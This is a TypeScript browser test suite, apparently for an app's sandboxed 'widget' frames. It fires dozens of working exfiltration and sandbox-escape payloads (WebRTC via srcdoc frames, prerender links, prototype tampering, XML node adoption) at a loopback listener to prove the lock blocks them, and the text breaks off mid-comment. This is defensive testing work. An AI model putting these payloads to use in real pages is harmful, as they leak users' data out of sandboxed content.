import dgram from 'node:dgram';
import fs from 'node:fs';
import http from 'node:http';
import net from 'node:net';
import os from 'node:os';
import path from 'node:path';
import type { BrowserContext, Page } from 'playwright-core';
import { afterAll, beforeAll, describe, expect, it, vi } from 'vitest';
import { startHarness, type Harness } from './harness.js';
import { BROWSERS_REQUIRED, browserPath, openBrowser, type BrowserName } from './real-browsers.js';
import { widgetBundle } from './widget-bundle.js';

/**
 * What a widget's locked frame can reach, in real browsers. These tests ARE the
 * definition of "locked" (work/specs/proposed/widgets.md).
 *
 * Every attack also runs WITHOUT the lock (the control), and must succeed there:
 * an attack that never worked proves nothing when it fails. The prototype had
 * two such tests, and a leak behind each.
 */

// The whole suite runs beside this one, and a busy machine makes a browser slow.
vi.setConfig({ testTimeout: 40_000 });

/** Something outside that must hear nothing: TCP and UDP on loopback. */
interface Outside {
  url: string;
  stun: string;
  /** Requests that arrived. */
  requests: string[];
  /** Connections, also those opened and never used. */
  connections: number;
  packets: number;
  close(): void;
}

async function outside(): Promise<Outside> {
  const o = { requests: [] as string[], connections: 0, packets: 0 } as Outside;
  const tcp = net.createServer((s) => {
    o.connections++;
    s.on('error', () => {});
    s.on('data', (d) => {
      o.requests.push(String(d).split('\r\n')[0]);
      s.end('HTTP/1.1 200 OK\r\nContent-Type: text/html\r\nAccess-Control-Allow-Origin: *\r\nContent-Length: 1\r\nConnection: close\r\n\r\nx');
    });
  });
  const udp = dgram.createSocket('udp4');
  udp.on('message', () => o.packets++);
  await new Promise<void>((r) => tcp.listen(0, '127.0.0.1', r));
  await new Promise<void>((r) => udp.bind(0, '127.0.0.1', r));
  o.url = `http://127.0.0.1:${(tcp.address() as net.AddressInfo).port}/`;
  o.stun = `stun:127.0.0.1:${udp.address().port}`;
  o.close = () => {
    tcp.close();
    udp.close();
  };
  return o;
}

const END = '<' + '/script>';
const script = (js: string) => `<script>${js}${END}`;
/** Text for the inside of a script, with every `<` hidden: the lock cleans the
 *  widget's whole page first, scripts included, and would defuse the attack before
 *  it reaches what it is meant to test. */
const str = (s: string) => JSON.stringify(s).replaceAll('<', '\\x3c');
const attr = (s: string) => s.replaceAll('&', '&amp;').replaceAll('"', '&quot;');
/** Say that the widget's code really ran, whatever the attack threw. */
const RAN = `parent.postMessage({ran:true},'*')`;
const run = (js: string) => script(`try{${js}}catch(e){}finally{${RAN}}`);
const rtc = (stun: string) =>
  `(()=>{const p=new RTCPeerConnection({iceServers:[{urls:'${stun}'}]});p.createDataChannel('x');p.createOffer().then(o=>p.setLocalDescription(o))})()`;

type Attack = {
  html: (url: string, stun: string) => string;
  /** Browsers where it gets out without the lock. Elsewhere the control is
   *  skipped by name: that browser does not have the hole, or not headless. */
  works: BrowserName[];
};
const both: BrowserName[] = ['chromium', 'firefox'];
const LINK = (rel: string, extra = '') => (u: string) => `<link rel="${rel}" ${extra} href="${u}${rel}">` + run('');

const ATTACKS: Record<string, Attack> = {
  // Plain requests.
  fetch: { works: both, html: (u) => run(`fetch('${u}').catch(()=>{})`) },
  xhr: { works: both, html: (u) => run(`const x=new XMLHttpRequest();x.open('GET','${u}');x.send()`) },
  websocket: { works: both, html: (u) => run(`new WebSocket('${u.replace('http', 'ws')}')`) },
  eventsource: { works: both, html: (u) => run(`new EventSource('${u}')`) },
  beacon: { works: both, html: (u) => run(`navigator.sendBeacon('${u}','x')`) },
  image: { works: both, html: (u) => run(`new Image().src='${u}'`) },
  'css image': { works: both, html: (u) => `<style>body{background:url(${u})}</style><p>x</p>` + run('') },
  'css import': { works: both, html: (u) => `<style>@import "${u}";</style>` + run('') },
  font: { works: both, html: (u) => `<style>@font-face{font-family:x;src:url(${u})}p{font-family:x}</style><p>x</p>` + run('') },
  'svg image': { works: both, html: (u) => `<svg width="9" height="9"><image width="9" height="9" href="${u}"/></svg>` + run('') },
  'script src': { works: both, html: (u) => `<script src="${u}">${END}` + run('') },
  'dynamic import': { works: both, html: (u) => run(`import('${u}').catch(()=>{})`) },
  video: { works: both, html: (u) => `<video src="${u}" preload="auto"></video>` + run('') },
  worker: { works: both, html: (u) => run(`new Worker(URL.createObjectURL(new Blob(["fetch('${u}')"])))`) },
  'object element': { works: both, html: (u) => `<object data="${u}"></object>` + run('') },
  'embed element': { works: both, html: (u) => `<embed src="${u}">` + run('') },
  'anchor ping': { works: ['chromium'], html: (u) => run(`const a=document.createElement('a');a.href='#x';a.ping='${u}';document.documentElement.append(a);a.click()`) },
  // Links: the CSP does not cover all of them.
  'link stylesheet': { works: both, html: LINK('stylesheet') },
  'link prefetch': { works: both, html: LINK('prefetch') },
  'link preload': { works: both, html: LINK('preload', 'as="image"') },
  'link modulepreload': { works: both, html: LINK('modulepreload') },
  'link prerender': { works: ['chromium'], html: LINK('prerender') },
  'link prerender, made by script': {
    works: ['chromium'],
    html: (u) => run(`const l=document.createElement('link');l.rel='prerender';l.href='${u}';document.head.append(l)`),
  },
  'link prerender, innerHTML': { works: ['chromium'], html: (u) => `<div id=d></div>` + run(`d.innerHTML=${str(`<link rel=prerender href="${u}">`)}`) },
  'link prerender, customised element': {
    works: ['chromium'],
    html: (u) => run(`class L extends HTMLLinkElement{};customElements.define('x-l',L,{extends:'link'});const l=new L();l.rel='prerender';l.href='${u}';document.head.append(l)`),
  },
  'link prerender, XML': {
    works: ['chromium'],
    html: (u) =>
      run(
        `const d=new DOMParser().parseFromString('\\x3ch:link xmlns:h="http://www.w3.org/1999/xhtml" rel="prerender" href="${u}"/>','application/xml');document.head.append(document.adoptNode(d.documentElement))`,
      ),
  },
  'link prerender, innerHTML in an XML document': {
    works: ['chromium'],
    html: (u) =>
      run(
        `const d=document.implementation.createDocument('','r');d.documentElement.innerHTML='\\x3ch:link xmlns:h="http://www.w3.org/1999/xhtml" rel="prerender" href="${u}"/>';document.head.append(document.adoptNode(d.documentElement.firstChild))`,
      ),
  },
  'attribution source': { works: ['chromium'], html: (u) => `<img attributionsrc="${u}">` + run('') },
  // No control: they work in a top page only (checked with an https target in
  // both browsers), never in a frame, locked or not.
  'speculation rules': {
    works: [],
    html: (u) => `<script type="speculationrules">{"prefetch":[{"source":"list","urls":["${u}"],"eagerness":"immediate"}]}${END}` + run(''),
  },
  // Navigation: only the page's frame-src rule stops the first four.
  'navigate itself': { works: both, html: (u) => run(`location='${u}'`) },
  'meta refresh': { works: both, html: (u) => `<meta http-equiv="refresh" content="0;url=${u}">` + run('') },
  'click a link': { works: both, html: (u) => `<a id=a href="${u}">x</a>` + run('a.click()') },
  'submit a form': { works: both, html: (u) => `<form id=f action="${u}"><input name=q value=typed></form>` + run('f.submit()') },
  'navigate the page': { works: both, html: (u) => run(`top.location='${u}'`) },
  popup: { works: both, html: (u) => run(`window.open('${u}')`) },
  'popup link': { works: both, html: (u) => `<a id=a target=_blank href="${u}">x</a>` + run('a.click()') },
  'nested frame': { works: both, html: (u) => `<iframe src="${u}"></iframe>` + run('') },
  // WebRTC, which no CSP covers, in this frame and in every fresh realm.
  webrtc: { works: both, html: (_, s) => run(rtc(s)) },
  'webrtc in a srcdoc frame': { works: both, html: (_, s) => `<iframe srcdoc="${attr(script(rtc(s)))}"></iframe>` + run('') },
  'webrtc in a srcdoc frame made by script': { works: both, html: (_, s) => run(`const f=document.createElement('iframe');f.srcdoc=${str(script(rtc(s)))};document.documentElement.append(f)`) },
  'webrtc in a srcdoc frame, insertAdjacentHTML': {
    works: both,
    html: (_, s) => run(`document.documentElement.insertAdjacentHTML('beforeend',${str(`<iframe srcdoc="${attr(script(rtc(s)))}"></iframe>`)})`),
  },
  'webrtc in a srcdoc frame, shadow root': {
    works: both,
    html: (_, s) => `<div id=d></div>` + run(`d.attachShadow({mode:'closed'}).innerHTML=${str(`<iframe srcdoc="${attr(script(rtc(s)))}"></iframe>`)}`),
  },
  'webrtc in a srcdoc frame, setHTMLUnsafe': {
    works: both,
    html: (_, s) => `<div id=d></div>` + run(`d.setHTMLUnsafe(${str(`<iframe srcdoc="${attr(script(rtc(s)))}"></iframe>`)})`),
  },
  'webrtc in a srcdoc frame, createContextualFragment': {
    works: both,
    html: (_, s) => run(`document.documentElement.append(document.createRange().createContextualFragment(${str(`<iframe srcdoc="${attr(script(rtc(s)))}"></iframe>`)}))`),
  },
  'webrtc in a srcdoc frame, execCommand': {
    works: both,
    html: (_, s) =>
      `<div id=d contenteditable>x</div>` +
      run(`d.focus();getSelection().selectAllChildren(d);document.execCommand('insertHTML',false,${str(`<iframe srcdoc="${attr(script(rtc(s)))}"></iframe>`)})`),
  },
  'webrtc in a srcdoc frame, document.write in halves': {
    works: both,
    html: (_, s) => run(`document.write('\\x3cifr');document.write(${str(`ame srcdoc="${attr(script(rtc(s)))}"></iframe>`)})`),
  },
  'webrtc in a javascript: frame': { works: both, html: (_, s) => run(`const f=document.createElement('iframe');f.src='javascript:'+${str(rtc(s))};document.documentElement.append(f)`) },
  'webrtc borrowed from an empty frame': {
    works: both,
    html: (_, s) => run(`const f=document.createElement('iframe');document.documentElement.append(f);window.RTCPeerConnection=f.contentWindow.RTCPeerConnection;${rtc(s)}`),
  },
  'webrtc after going to data:': { works: both, html: (_, s) => run(`location='data:text/html,'+encodeURIComponent(${str(script(rtc(s)))})`) },
  'webrtc after going to blob:': { works: both, html: (_, s) => run(`location=URL.createObjectURL(new Blob([${str(script(rtc(s)))}],{type:'text/html'}))`) },
  'webrtc after going to javascript:': { works: both, html: (_, s) => run(`location='javascript:'+encodeURIComponent(${str(str(script(rtc(s))))})`) },
  'webrtc after document.open': { works: both, html: (_, s) => script(`${RAN};setTimeout(()=>{document.open();document.write(${str(script(rtc(s)))});document.close()},50)`) },
  // Turn the lock's own tools against it.
  'webrtc, with RegExp and Reflect replaced': {
    works: both,
    html: (_, s) =>
      `<div id=d></div>` +
      run(
        `RegExp.prototype.exec=()=>null;RegExp.prototype[Symbol.replace]=(x)=>x;String.prototype.replace=function(){return this};Reflect.apply=(f,t)=>t;Function.prototype.call=Function.prototype.apply=()=>'';Object.prototype.iframe=false;` +
          `d.innerHTML=${str(`<iframe srcdoc="${attr(script(rtc(s)))}"></iframe>`)}`,
      ),
  },
  'webrtc in a frame from an XHTML template': {
    works: both,
    html: (_, s) =>
      run(
        `const d=new DOMParser().parseFromString(${str(`<h:template xmlns:h="http://www.w3.org/1999/xhtml"><h:iframe srcdoc="${attr(attr(script(rtc(s))).replaceAll('<', '&lt;'))}"/></h:template>`).replaceAll('&amp;', '&')},'application/xml');` +
          `document.documentElement.append(document.importNode(d.documentElement.content,true))`,
      ),
  },
  'link prerender, createDocument': {
    works: ['chromium'],
    html: (u) =>
      run(
        `const l=document.implementation.createDocument('http://www.w3.org/1999/xhtml','link').documentElement;l.rel='prerender';l.href='${u}';document.head.append(document.adoptNode(l))`,
      ),
  },
  'webrtc in a srcdoc frame, createDocument': {
    works: both,
    html: (_, s) =>
      run(
        `const f=document.implementation.createDocument('http://www.w3.org/1999/xhtml','iframe').documentElement;f.srcdoc=${str(script(rtc(s)))};document.documentElement.append(document.adoptNode(f))`,
      ),
  },
  ...Object.fromEntries(
    // The element goes to an XML document while its new HTML is turned to text.
    (
      [
        ['innerHTML', `e.innerHTML=late`],
        ['insertAdjacentHTML', `e.insertAdjacentHTML('beforeend',late)`],
        ['insertAdjacentHTML place', `e.insertAdjacentHTML({toString(){x.adoptNode(e);return 'beforeend'}},H)`],
      ] as const
    ).map(([how, set]) => [
      `webrtc in a srcdoc frame, moved to XML during ${how}`,
      {
        works: both,
        html: (_: string, s: string) =>
          run(
            `const x=document.implementation.createDocument('','r'),e=document.createElement('div'),H='\\x3ch:iframe xmlns:h="http://www.w3.org/1999/xhtml"/>',late={toString(){x.adoptNode(e);return H}};${set};` +
              `const f=e.firstChild;f.srcdoc=${str(script(rtc(s)))};document.documentElement.append(document.adoptNode(e))`,
          ),
      },
    ]),
  ),
  'webrtc in a srcdoc frame, trusted types default policy': {
    works: both,
    html: (_, s) =>
      `<meta http-equiv="Content-Security-Policy" content="require-trusted-types-for 'script'"><div id=d></div>` +
      run(`trustedTypes.createPolicy('default',{createHTML:()=>${str(`<iframe srcdoc="${attr(script(rtc(s)))}"></iframe>`)}});d.innerHTML='x'`),
  },
  'webrtc, with an object that changes its text': {
    works: both,
    html: (_, s) => `<div id=d></div>` + run(`let n=0;d.innerHTML={toString:()=>n++?'x':${str(`<IFRAME\tsrcdoc="${attr(script(rtc(s)))}"></IFRAME>`)}}`),
  },
};

/** The known gap: attacks that make the browser look up the name, and connect,
 *  before it refuses. Nothing is requested. See the spec, "What the lock does not
 *  stop". */
const KNOWN: Record<BrowserName, string[]> = {
  chromium: ['navigate itself', 'meta refresh', 'click a link', 'submit a form'],
  firefox: [],
};

const NAMES: BrowserName[] = ['chromium', 'firefox'];
const missing = (n: BrowserName) => browserPath(n) === null;

if (BROWSERS_REQUIRED) {
  it('has the browsers this run was told to use', () => {
    expect(NAMES.filter(missing)).toEqual([]);
  });
}

const SHELL = '<!doctype html><html><head><title>w</title></head><body><main id="host"></main></body></html>';

let harness: Harness;
/** Pages with NO protection, for the controls. On loopback like the real one:
 *  Chromium keeps pages from elsewhere away from it, which would hide a leak. */
let bare: http.Server;
let bareUrl = '';
const barePages = new Map<string, string>();
let bundle = '';
let tmp = '';
const contexts: BrowserContext[] = [];

function setWidgets(enabled: boolean | undefined): void {
  const file = path.join(path.dirname(harness.agentDir), 'wherever-config', 'config.json');
  fs.writeFileSync(file, JSON.stringify(enabled === undefined ? {} : { widgets: { enabled } }));
}
const profile = () => fs.mkdtempSync(path.join(tmp, 'profile-'));
const sleep = (ms: number) => new Promise((r) => setTimeout(r, ms));

beforeAll(async () => {
  if (NAMES.every(missing)) return;
  tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'wherever-widgets-'));
  const staticDir = path.join(tmp, 'static');
  fs.mkdirSync(staticDir);
  fs.writeFileSync(path.join(staticDir, 'index.html'), SHELL);
  bundle = await widgetBundle();
  harness = await startHarness({ env: { WHEREVER_TEST_STATIC_DIR: staticDir } });
  setWidgets(true);
  bare = http.createServer((req, res) => {
    res.setHeader('Content-Type', 'text/html');
    res.end(barePages.get(req.url ?? '') ?? SHELL);
  });
  await new Promise<void>((r) => bare.listen(0, '127.0.0.1', r));
  bareUrl = `http://127.0.0.1:${(bare.address() as net.AddressInfo).port}`;
}, 60_000);

afterAll(async () => {
  for (const c of contexts) await Promise.race([c.close().catch(() => {}), sleep(5000)]);
  await harness?.cleanup();
  bare?.close();
  if (tmp) fs.rmSync(tmp, { recursive: true, force: true });
}, 60_000);

/** A page of the real server, with the widget modules in it. */
async function openPage(context: BrowserContext, url = `http://127.0.0.1:${harness.port}/`): Promise<Page> {
  const page = await context.newPage();
  await page.goto(url);
  await page.addScriptTag({ content: bundle + `;window.ran=0;addEventListener('message',e=>{if(e.data&&e.data.ran)window.ran++});` });
  return page;
}

/** Run a widget the way the app does. */
const open = (page: Page, html: string): Promise<string> =>
  page.evaluate(
    async (html) => (await (window as any).widgets.openWidget(document.body, { key: String(Math.random()), title: 't', html })).status,
    html,
  );

describe.each(NAMES)('a widget frame in %s', (name) => {
  describe.skipIf(missing(name))(missing(name) ? 'SKIPPED: this browser is not installed' : 'installed', () => {
    let context: BrowserContext;
    beforeAll(async () => {
      context = await openBrowser(name, profile());
      contexts.push(context);
    }, 60_000);

    /** Run one attack and report what the outside heard. */
    async function attack(a: Attack, locked: boolean, wait: number) {
      const o = await outside();
      const html = a.html(o.url, o.stun);
      const page = locked ? await openPage(context) : await context.newPage();
      try {
        if (locked) {
          expect(await open(page, html)).toBe('running');
          // The attack must have been tried, or its silence means nothing.
          await page.waitForFunction(() => (window as any).ran > 0, null, { timeout: 20_000 });
          await sleep(wait);
        } else {
          const at = `/${Math.random()}`;
          barePages.set(at, `<!doctype html><body><iframe srcdoc="${attr('<!doctype html>' + html)}"></iframe>`);
          await page.goto(bareUrl + at, { waitUntil: 'commit' }).catch(() => {});
          for (let i = 0; i < 60 && !o.requests.length && !o.packets; i++) await sleep(100);
        }
        return { requests: o.requests, packets: o.packets, connections: o.connections };
      } finally {
        await page.close().catch(() => {});
        o.close();
      }
    }

    const pair = (title: string, a: Attack, wait: number) => {
      it(title, { timeout: 30_000 }, async () => {
        const heard = await attack(a, true, wait);
        expect({ requests: heard.requests, packets: heard.packets }).toEqual({ requests: [], packets: 0 });
        if (!KNOWN[name].includes(title)) expect(heard.connections).toBe(0);
      });
      it.skipIf(!a.works.includes(name))(`${title}: control, gets out without the lock`, { timeout: 30_000, retry: 2 }, async () => {
        const heard = await attack(a, false, wait);
        expect(heard.requests.length + heard.packets).toBeGreaterThan(0);
      });
    };
    const prerender = (title: string) => title.includes('prerender');
    describe.concurrent('nothing gets out', () => {
      for (const [title, a] of Object.entries(ATTACKS)) if (!prerender(title)) pair(title, a, 1200);
    });
    // One at a time and with a longer look: Chromium prerenders one page per half
    // second in the whole browser, so side by side they hide each other.
    describe('nothing gets out, prerender', () => {
      for (const [title, a] of Object.entries(ATTACKS)) if (prerender(title)) pair(title, a, 2000);
    });

    /** Run a widget and return what it posts as `{report}`. */
    async function report(js: string, before = '', page?: Page): Promise<any> {
      const p = page ?? (await openPage(context));
      try {
        await p.evaluate(() => addEventListener('message', (e) => e.data?.report !== undefined && ((window as any).report = e.data)));
        expect(await open(p, `${before}<script>(async()=>{parent.postMessage({report:await(async()=>{${js}})()},'*')})()${END}`)).toBe('running');
        return (await (await p.waitForFunction(() => (window as any).report, null, { timeout: 60_000 })).jsonValue()).report;
      } finally {
        await p.close();
      }
    }

    // A new browser from here on: a hundred attacks leave the first one slow.
    it('(opens a new browser for the rest)', async () => {
      const used = context;
      context = await openBrowser(name, profile());
      contexts.push(context);
      await used.close();
    });

    it('cannot read the page, its storage, its cookies or its own', async () => {
      const got = await report(`const o={};const t=(n,f)=>{try{o[n]='READ '+f()}catch(e){o[n]=e.name}};
        t('storage',()=>localStorage.length);t('session',()=>sessionStorage.length);t('cookie',()=>document.cookie);t('parentStorage',()=>parent.localStorage.length);
        t('parentPage',()=>parent.document.title);t('parentHref',()=>parent.location.href);t('frameElement',()=>frameElement);
        o.indexedDB=await new Promise(r=>{try{const q=indexedDB.open('x');q.onsuccess=()=>r('READ');q.onerror=()=>r('refused')}catch(e){r('refused')}});
        o.origin=self.origin;return o`);
      expect(got).toEqual({
        storage: 'SecurityError',
        session: 'SecurityError',
        cookie: 'SecurityError',
        parentStorage: 'SecurityError',
        parentPage: 'SecurityError',
        parentHref: 'SecurityError',
        frameElement: 'READ null',
        indexedDB: 'refused',
        origin: 'null',
      });
    });

    it('gets no device, dialog or popup', async () => {
      const got = await report(`const o={};const t=async(n,f)=>{o[n]=await Promise.race([(async()=>f())().then(()=>'GOT IT',()=>'refused'),new Promise(r=>setTimeout(r,3000,'no answer'))])};
        await t('microphone',()=>navigator.mediaDevices.getUserMedia({audio:true}));await t('screen',()=>navigator.mediaDevices.getDisplayMedia({video:true}));
        await t('position',()=>new Promise((r,x)=>navigator.geolocation.getCurrentPosition(r,x)));
        await t('popup',()=>{if(!window.open('about:blank'))throw 0});return o`);
      expect(got).toEqual({ microphone: 'refused', screen: 'refused', position: 'refused', popup: 'refused' });
    });

    it('runs what an agent usually writes', async () => {
      const got = await report(
        `await new Promise(r=>setTimeout(r,200));
         document.querySelector('#plus').click();document.querySelector('#send').click();
         const list=document.querySelector('ul');list.innerHTML='<li>one</li><li onclick="count+=10">two</li>';list.lastChild.click();
         list.insertAdjacentHTML('beforeend','<li>three</li>');
         customElements.define('x-chip',class extends HTMLElement{connectedCallback(){this.textContent='chip'}});
         const chip=document.createElement('x-chip');document.body.append(chip);
         const svg=document.createElementNS('http://www.w3.org/2000/svg','svg');document.body.append(svg);
         const c=document.createElement('canvas').getContext('2d');c.fillRect(0,0,1,1);
         const parsed=new DOMParser().parseFromString('<p>hi</p>','text/html').body.textContent;
         const xml=new DOMParser().parseFromString('<a><b/><link/></a>','application/xml').documentElement.childNodes.length;
         return {count,ready,submitted,items:list.children.length,chip:chip.textContent,parsed,xml,title:document.title,mode:document.compatMode,
           colour:getComputedStyle(document.body).color,head:!!document.head.querySelector('title'),after:document.querySelector('#after').parentNode.localName,template:document.querySelector('template').content.childElementCount,smaller:3<items.length}`,
        `<!doctype html><html><head><link rel="stylesheet" href="https://fonts.example/x.css"><title>Mine</title><style>body{color:rgb(1, 2, 3)}</style></head><body>
         <button id=plus onclick="count++">+</button><form onsubmit="event.preventDefault();submitted=true"><button id=send>Send</button></form><ul></ul><iframe src=x></iframe><p id=after></p><template><i></i></template>
         <script>let count=0,ready=false,submitted=false;const items=[1,2,3,4];document.addEventListener('DOMContentLoaded',()=>{ready=true})${END}`,
      );
      expect(got).toEqual({
        count: 11, ready: true, submitted: true, items: 3, chip: 'chip', parsed: 'hi', xml: 2, title: 'Mine', mode: 'CSS1Compat',
        colour: 'rgb(1, 2, 3)', head: true, after: 'body', template: 1, smaller: true,
      });
    });

    it('says what is missing when a widget wants a frame or a link', async () => {
      const got = await report(`const o={};for(const n of ['iframe','link','OBJECT'])try{document.createElement(n)}catch(e){o[n]=e.message}
        try{document.createElementNS('http://www.w3.org/1999/xhtml','x:embed')}catch(e){o.ns=e.message}
        try{document.write('x')}catch(e){o.write=e.message} o.fetch=typeof fetch;return o`);
      expect(got).toEqual({
        iframe: '<iframe> is not available in a widget',
        link: '<link> is not available in a widget',
        OBJECT: '<object> is not available in a widget',
        ns: '<embed> is not available in a widget',
        write: 'document.write is not available in a widget',
        fetch: 'undefined',
      });
    });

    // Not a list of names: call everything on the prototypes of whatever can make
    // nodes, and look at what comes back. The control finds the known makers.
    it('gets no frame or link out of any method of the DOM', { timeout: 90_000 }, async () => {
      const probe = `const X='http://www.w3.org/1999/xhtml',bad=/^(iframe|frame|object|embed|link|frameset)$/,found=new Set();
        const has=v=>{if(!v||typeof v!=='object')return false;const n=v.documentElement||v.content||v;if(!(n instanceof Node)||n instanceof Attr)return false;
          return bad.test(n.localName)||!!(n.querySelector&&n.querySelector('iframe,frame,object,embed,link'))};
        const skip=/^(constructor|close|remove|replaceWith|replaceChildren|before|after|normalize|requestFullscreen|requestPointerLock|requestStorageAccess.*|startViewTransition|exitFullscreen|exitPointerLock|exitPictureInPicture)$/;
        const targets=()=>[document,document.implementation,new Document(),document.implementation.createHTMLDocument('t'),document.createRange(),document.createElement('div'),document.createElement('template'),document.createElement('table'),document.createElement('select'),new DOMParser(),document.createDocumentFragment(),document.createElement('div').attachShadow({mode:'open'}),customElements];
        const args=[];for(const n of ['iframe','link','x:iframe','x:link'])args.push([n],[X,n],[X,n,null],['<'+n+'>'],['<'+n+' src=x>','text/html'],['<'+n+' xmlns="'+X+'" xmlns:x="'+X+'"/>','application/xml'],['<'+n+' xmlns="'+X+'" xmlns:x="'+X+'"/>','application/xhtml+xml'],['beforeend','<'+n+'>']);
        for(let i=0;i<targets().length;i++){const names=new Set();for(let o=targets()[i];o&&o!==Object.prototype;o=Object.getPrototypeOf(o))for(const k of Object.getOwnPropertyNames(o))names.add(k);
          for(const k of names){if(skip.test(k))continue;for(const a of args){const t=targets()[i];let r;
            try{const d=typeof t[k];if(d==='function'){r=t[k](...a)}else if(t!==document&&/html/i.test(k)){t[k]=a[a.length-1].startsWith('<')?a[a.length-1]:a[0]}else continue}catch(e){}
            if(r&&typeof r.then==='function')r.catch(()=>{});
            if(has(r)||(t!==document&&has(t)))found.add(k)}}}
        return [...found].sort()`;
      expect(await report(probe)).toEqual([]);
      const page = await openPage(context, bareUrl);
      const free = await page.evaluate(`(async()=>{${probe}})()`);
      expect(free).toEqual(
        expect.arrayContaining(['createContextualFragment', 'createDocument', 'createElement', 'createElementNS', 'innerHTML', 'insertAdjacentHTML', 'parseFromString']),
      );
      await page.close();
    });

    it('lets nothing but text be pasted', async () => {
      const html =
        `<p id=src>copy me</p><div id=d contenteditable>x</div>` +
        script(`document.addEventListener('copy',e=>{e.preventDefault();e.clipboardData.setData('text/html','<b>rich</b><iframe src="about:blank"></iframe>');e.clipboardData.setData('text/plain','plain')});
          d.addEventListener('input',()=>parent.postMessage({pasted:d.innerHTML},'*'))`);
      // Changing the kind of field between the paste and its insertion.
      const switching = html + script(`d.addEventListener('paste',()=>d.contentEditable='plaintext-only');d.addEventListener('beforeinput',()=>d.contentEditable='true')`);
      const paste = async (page: Page) => {
        await page.evaluate(() => addEventListener('message', (e) => e.data?.pasted && ((window as any).pasted = e.data.pasted)));
        const f = page.frameLocator('iframe');
        let got: unknown;
        for (let i = 0; i < 6 && !got; i++) {
          await f.locator('#src').click();
          await page.keyboard.press('Control+C');
          await f.locator('#d').click();
          await page.keyboard.press('Control+V');
          await sleep(500 * (i + 1));
          got = await page.evaluate(() => (window as any).pasted);
        }
        await page.close();
        return got as string;
      };
      for (const h of [html, switching]) {
        const page = await openPage(context);
        expect(await open(page, h)).toBe('running');
        const pasted = await paste(page);
        expect(pasted).toContain('plain');
        expect(pasted).not.toMatch(/<(b|iframe)/);
      }
      const at = `/${Math.random()}`;
      barePages.set(at, `<!doctype html><body><iframe sandbox="allow-scripts" srcdoc="${attr(html)}"></iframe>`);
      expect(await paste(await openPage(context, bareUrl + at))).toContain(name === 'chromium' ? '<iframe' : '<b>');
    });

    // The lock removes every method with "html" in its name that it does not
    // guard. This finds ways to make elements from text that a NEW browser adds
    // under another name: read what it does, then guard it or list it here.
    it('knows every way this browser makes elements from text', async () => {
      const got = await report(`const found=new Set();for(const n of Object.getOwnPropertyNames(window)){let c;try{c=window[n]}catch{continue}
        if(typeof c!=='function'||!c.prototype)continue;
        for(const o of [c,c.prototype])for(const k of Object.getOwnPropertyNames(o))if(/html|srcdoc|markup|parsefrom|contextual|^write(ln)?$|streamappend/i.test(k))found.add(n+'.'+k)}
        return [...found].sort()`);
      const known = [
        'DOMImplementation.createHTMLDocument', 'DOMParser.parseFromString', 'Document.write', 'Document.writeln',
        'Element.getHTML', 'Element.innerHTML', 'Element.insertAdjacentHTML', 'Element.outerHTML',
        'HTMLIFrameElement.srcdoc', 'ShadowRoot.getHTML', 'ShadowRoot.innerHTML',
        // Not elements.
        'Clipboard.write', 'FileSystemWritableFileStream.write', 'WritableStreamDefaultWriter.write',
      ];
      expect(got.filter((k: string) => !known.includes(k))).toEqual([]);
    });

    it('shows nothing at all when the lock cannot be put in place', async () => {
      const page = await openPage(context);
      const seen = await page.evaluate(async (end) => {
        const w = (window as any).widgets;
        const messages: unknown[] = [];
        addEventListener('message', (e) => messages.push(e.data));
        const show = async (spoil: string) => {
          const f = document.createElement('iframe');
          f.setAttribute('sandbox', w.FRAME_SANDBOX);
          f.srcdoc = w.frameDocument(`<script>parent.postMessage('widget ran','*')${end}`).replace('<script>', `<script>${spoil}${end}<script>`);
          document.body.append(f);
          await new Promise((r) => setTimeout(r, 700));
        };
        await show('');
        // Its height comes too, when the browser gets to it.
        const normal = messages.splice(0).filter((m: any) => m?.widget !== 'size');
        await show(`Object.defineProperty(window,'RTCPeerConnection',{value:1,configurable:false})`);
        return { normal, spoiled: messages };
      }, END);
      expect(seen).toEqual({ normal: [{ widget: 'locked' }, 'widget ran'], spoiled: [] });
      await page.close();
    });

    it('takes a frame out again if the widget ever gets one', async () => {
      const ways = ['webrtc in a srcdoc frame', 'webrtc in a srcdoc frame made by script', 'webrtc in a srcdoc frame, shadow root', 'webrtc in a srcdoc frame, createDocument'];
      const packets = async (title: string, second: boolean) => {
        const o = await outside();
        const page = await openPage(context);
        await page.evaluate(
          ([html, second]) => {
            const w = (window as any).widgets;
            // The first barrier off, and the second one too for the control.
            const swap = (s: string, from: string, to: string) => {
              if (!s.includes(from)) throw new Error('not in the lock: ' + from);
              return s.replaceAll(from, to);
            };
            let doc = swap(w.frameDocument(html), 'forbidden[n] = true', 'forbidden[n] = false');
            doc = swap(doc, "tags('iframe|", "tags('no-such-tag|");
            if (!second) doc = swap(doc, 'apply(observe, watcher', 'void (0, watcher');
            const f = document.createElement('iframe');
            f.setAttribute('sandbox', w.FRAME_SANDBOX);
            f.srcdoc = doc;
            document.body.append(f);
          },
          [ATTACKS[title].html(o.url, o.stun), second] as const,
        );
        await page.waitForFunction(() => (window as any).ran > 0, null, { timeout: 20_000 });
        for (let i = 0; i < (second ? 15 : 60) && !o.packets; i++) await sleep(100);
        await page.close();
        o.close();
        return o.packets;
      };
      for (const title of ways) {
        expect([title, await packets(title, false)]).not.toEqual([title, 0]);
        expect([title, await packets(title, true)]).toEqual([title, 0]);
      }
    });

    it("needs the page's rule: without it the same frame can navigate out", async () => {
      const o = await outside();
      const page = await openPage(context, bareUrl);
      await page.evaluate((html) => {
        const w = (window as any).widgets;
        const f = document.createElement('iframe');
        f.setAttribute('sandbox', w.FRAME_SANDBOX);
        f.srcdoc = w.frameDocument(html);
        document.body.append(f);
      }, ATTACKS['navigate itself'].html(o.url, ''));
      for (let i = 0; i < 60 && !o.requests.length; i++) await sleep(100);
      expect(o.requests.length).toBeGreaterThan(0);
      o.close();
      await page.close();
    });

    it('is not made on a page without the rule, whatever the page says', async () => {
      // No mark (another host, `web:dev`), then a mark whose header a proxy dropped.
      for (const head of ['', '<meta name="wherever-widgets" content="locked">']) {
        const at = `/${Math.random()}`;
        barePages.set(at, `<!doctype html><head>${head}</head><body>`);
        const page = await openPage(context, bareUrl + at);
        expect(await open(page, 'x')).toBe('page-cannot-lock');
        expect(await page.locator('iframe').count()).toBe(0);
        await page.close();
      }
    });

    it('is not made when widgets are off', async () => {
      setWidgets(false);
      try {
        const page = await openPage(context);
        expect(await open(page, 'x')).toBe('page-cannot-lock');
        await page.close();
      } finally {
        setWidgets(true);
      }
    });

    /**
     * NOT closed, and not closable from a page: a browser may look up the NAME in
     * an address before it refuses to go there, and a name can carry data to
